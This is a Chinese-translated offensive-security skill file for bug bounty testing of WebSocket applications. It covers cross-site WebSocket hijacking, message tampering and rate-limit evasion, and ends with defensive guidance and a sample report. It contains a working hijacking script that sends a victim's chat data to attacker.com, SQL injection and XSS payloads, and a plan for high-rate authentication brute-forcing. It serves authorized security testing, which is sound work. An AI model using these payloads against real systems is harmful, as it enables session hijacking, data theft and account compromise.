---
name: websocket-hijacking-testing
title: WebSocket 安全与劫持
description: 识别并利用 WebSocket 通信中的漏洞，包括跨站 WebSocket 劫持（CSWSH）、未认证的消息伪造以及数据操纵。在审计交易平台、实时聊天应用或协作式仪表盘等实时应用时使用本技能。
platforms: [all]
severity_hint: 按实际影响评估（原难度：advanced）
tags: [websockets, cswsh, hijacking, message-spoofing, real-time-api, bug-hunting]
source: https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/bug-hunting/web-vulnerabilities/websocket-hijacking-testing/SKILL.md
license: Apache-2.0
author: CyberSkills-Elite
---

# WebSocket 安全与劫持

## 使用场景
- 当流量依赖 `wss://`（WebSocket Secure）协议而非标准 HTTPS API 请求时。
- 当攻击宣称具备“实时”同步能力的应用（实时股票行情、加密货币图表、即时通讯应用、多人在线游戏）时。
- 用于检测跨站 WebSocket 劫持（CSWSH），该漏洞允许攻击者在受害者的会话之上建立一个有效的双向套接字。


## 前置条件
- 来自漏洞赏金项目的授权范围与目标 URL
- 已配置浏览器代理的 Burp Suite Professional（或 Community）
- 熟悉 OWASP Top 10 与常见 Web 漏洞类别
- 用于模糊测试与枚举的 SecLists 字典

## 工作流程

### 阶段 1：分析握手过程

```http
# 概念：WebSocket 最初是一个寻求"升级"到 WebSocket 协议的标准 HTTP GET 请求。
# 如果服务器仅通过 Cookie 对其进行认证，而没有 CSRF 防护（例如 Anti-CSRF Token），
# 那么它就容易受到 CSWSH 攻击。

# 1. 在 Burp Suite 中拦截连接升级请求
GET /chat/socket HTTP/1.1
Host: wss.target.com
Connection: Upgrade
Upgrade: websocket
Sec-WebSocket-Version: 13
Cookie: session_id=xyz123...

# 观察：URL 或头中是否有 Anti-CSRF Token？（例如 `?token=random123`）
# 如果没有，且连接严格依赖 `session_id` Cookie，则进入阶段 2。
```

### 阶段 2：执行跨站 WebSocket 劫持（CSWSH）

```html
<!-- 概念：与 CSRF 类似，我们诱使受害者的浏览器执行某个操作。 -->
<!-- 然而，CSWSH 的破坏性更大，因为攻击者获得了对应用的持久化、双向 
     读/写连接，而普通 CSRF 是"打了就跑"。 -->

<!-- 1. 将该漏洞利用 Payload 托管在 attacker.com 上 -->
<!-- 当受害者访问该页面时，其浏览器会自动附带 `session_id` Cookie。 -->

<script>
    // 向目标发起 WebSocket 连接
    var ws = new WebSocket('wss://wss.target.com/chat/socket');
    
    // 当套接字打开时，发送模拟受害者的命令
    ws.onopen = function() {
        ws.send(JSON.stringify({"action": "get_chat_history"}));
    };
    
    // 当服务器返回庞大的聊天历史负载时……
    ws.onmessage = function(event) {
        // 将受害者的读取数据外传到我们的攻击者服务器
        fetch('https://attacker.com/log', {
            method: 'POST',
            body: event.data
        });
    };
</script>
```

### 阶段 3：操纵 WebSocket 消息（带内攻击）

```text
# 概念：开发者常常认为，因为这是套接字连接，标准的 Web 漏洞（SQLi、XSS）就不适用。
# 这完全是错误的。

# 1. 检查 Burp Suite 中的 WS History 标签页。
# 2. 重放/修改传入和传出的 JSON 消息。

# 攻击 A：通过套接字的盲 SQL 注入
发送：{"action": "fetch_user", "id": "1' OR SLEEP(10)--"}
# 如果套接字在回复前挂起 10 秒，则确认存在盲 SQLi。

# 攻击 B：存储型 XSS
发送：{"message": "<img src=x onerror=alert(1)>", "room": "general"}
# 所有其他已连接的客户端在其套接字渲染聊天内容时，会立即执行该 XSS。

# 攻击 C：IDOR（不安全的直接对象引用）
发送：{"action": "delete_message", "message_id": 999}
# 如果你能删除属于另一个用户的、你本无权限删除的消息。
```

### 阶段 4：通过套接字绕过速率限制

```text
# 概念：WAF 与速率限制器主要被配置为监控 HTTP 流量（例如每秒 5 个 POST 请求）。
# 一旦 WebSocket 建立，它就会绕过 HTTP 日志记录，允许无限量的消息轰炸。

# 攻击：通过 WS 进行应用层暴力破解
# 编写一个 Python 脚本，使用 `websockets` 库，在单个已建立的套接字连接上每秒发送 10,000 次认证尝试。
# WAF 对此将完全失明，因为它只看到 ONE（一个）已建立的 TCP 连接。
```

#### 决策点 🔀
```mermaid
flowchart TD
    A[Intercept WS Handshake] --> B{Relies solely on Cookies?}
    B -->|Yes| C{Contains Anti-CSRF Token / Sec-Token?}
    C -->|No| D[VULNERABLE: Execute Cross-Site WS Hijacking]
    B -->|No| E[Uses Authorization Headers (e.g., Bearer)]
    E --> F[Immune to CSWSH. Proceed to Message Manipulation.]
    C -->|Yes| F
    F --> G[Fuzz socket messages for XSS, SQLi, and IDOR]
```


## 🔵 蓝队检测与防御
- **Origin 头校验**：在 WebSocket 握手期间，服务器必须严格校验 `Origin` 头。如果初始请求并非来自可信的前端域，则拒绝 `101 Switching Protocols` 升级。
- **会话 Token 与 Cookie**：不要依赖环境浏览器 Cookie 进行 WebSocket 认证。相反，应在套接字打开后立即要求客户端在第一个数据帧中显式发送 Bearer Token 或 CSRF Token 来完成认证。
- **套接字速率限制**：在应用层对单个套接字标识每秒可处理的消息数量实施速率限制，以防止暴力破解与拒绝服务状况。

## 关键概念
| 概念 | 描述 |
|---------|-------------|
| WebSocket | 一种在单个 TCP 连接上提供持久化、全双工通信通道的协议 |
| CSWSH | 跨站 WebSocket 劫持；一种漏洞利用，允许攻击者建立一个以受害者身份认证的套接字 |
| 全双工（Full-Duplex） | 数据可以同时双向传输，独立于请求/响应周期 |

## 输出格式
```
漏洞赏金报告：CSWSH 导致 PII 外泄
====================================================
漏洞：跨站 WebSocket 劫持
严重程度：高（CVSS 8.1）
目标：wss://trading.target.com/live

描述：
该实时交易应用通过标准 HTTP 升级请求建立 WebSocket 连接，且仅依赖用户的环境会话 Cookie。握手机制未能校验 `Origin` 头，也缺少任何随机化的 CSRF Token。

攻击者可以将恶意 Payload 托管在外部站点上。当已登录的交易员访问攻击者的站点时，浏览器会静默地与 `trading.target.com` 建立 WebSocket 连接。关键在于，由于 WebSocket 是双向的，攻击者的脚本可以发出命令（例如 `{"command": "get_portfolio"}`）并读取服务器的响应，从而完全绕过同源策略约束。

复现步骤：
[包含 HTML Payload 脚本]
1. 在具有活跃交易会话的浏览器中打开攻击者的 HTML Payload。
2. 观察网络流量，确认投资组合数值被传输到攻击者的日志服务器。

影响：
实时账户数据、交易历史与投资组合余额被完全暴露。
```


## 💰 行业赏金支付统计（2024-2025）

| 公司/平台 | 支付总额 | 单笔最高 | 年份 |
|-----------------|------------|---------------|------|
| **Google VRP** | $17.1M | $250,000（CVE-2025-4609 Chrome 沙箱逃逸） | 2025 |
| **Microsoft** | $16.6M | （未披露） | 2024 |
| **Google VRP** | $11.8M | $100,115（Chrome MiraclePtr 绕过） | 2024 |
| **HackerOne（全部项目）** | $81M | $100,050（加密货币公司） | 2025 |
| **Meta/Facebook** | $2.3M | 最高 $300K（移动端代码执行） | 2024 |
| **Crypto.com（HackerOne）** | $2M 项目 | 最高 $2M | 2024 |
| **1Password（Bugcrowd）** | 最高 $1M | $1M（Bugcrowd 历史最高） | 2024 |
| **Samsung** | 最高 $1M | $1M（严重移动端缺陷） | 2025 |

**关键结论**：仅 Google 一家在 2025 年就支付了 $17.1M——同比增长 40%。Microsoft 支付了 $16.6M。
行业支付在增加，而不是减少。HackerOne 上严重级漏洞的平均赏金：$3,700（2023 年）。


## 📚 共享资源
> 关于适用于所有漏洞类别的跨领域方法论，请参阅：
> - [`_shared/references/elite-chaining-strategy.md`](../_shared/references/elite-chaining-strategy.md) — 漏洞利用链方法论与高赏金链式组合模式
> - [`_shared/references/elite-report-writing.md`](../_shared/references/elite-report-writing.md) — 面向 HackerOne 优化的报告写作、CWE 快速参考
> - [`_shared/references/real-world-bounties.md`](../_shared/references/real-world-bounties.md) — 按漏洞类别整理的已披露真实赏金案例

## 参考资料
- PortSwigger：[WebSocket security](https://portswigger.net/web-security/websockets)
- OWASP：[Testing for WebSockets](https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/11-Client-side_Testing/10-Testing_WebSockets)
- PayloadAllTheThings：[WebSocket vulnerabilities](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/WebSockets)

---

> 来源：[awesome-offensive-security-skills](https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/bug-hunting/web-vulnerabilities/websocket-hijacking-testing/SKILL.md)
> 作者：CyberSkills-Elite；许可证：Apache-2.0
> 本文件为中文逐句翻译；代码块、命令、Payload、URL 与专有名词保持原文，结构未做删改。
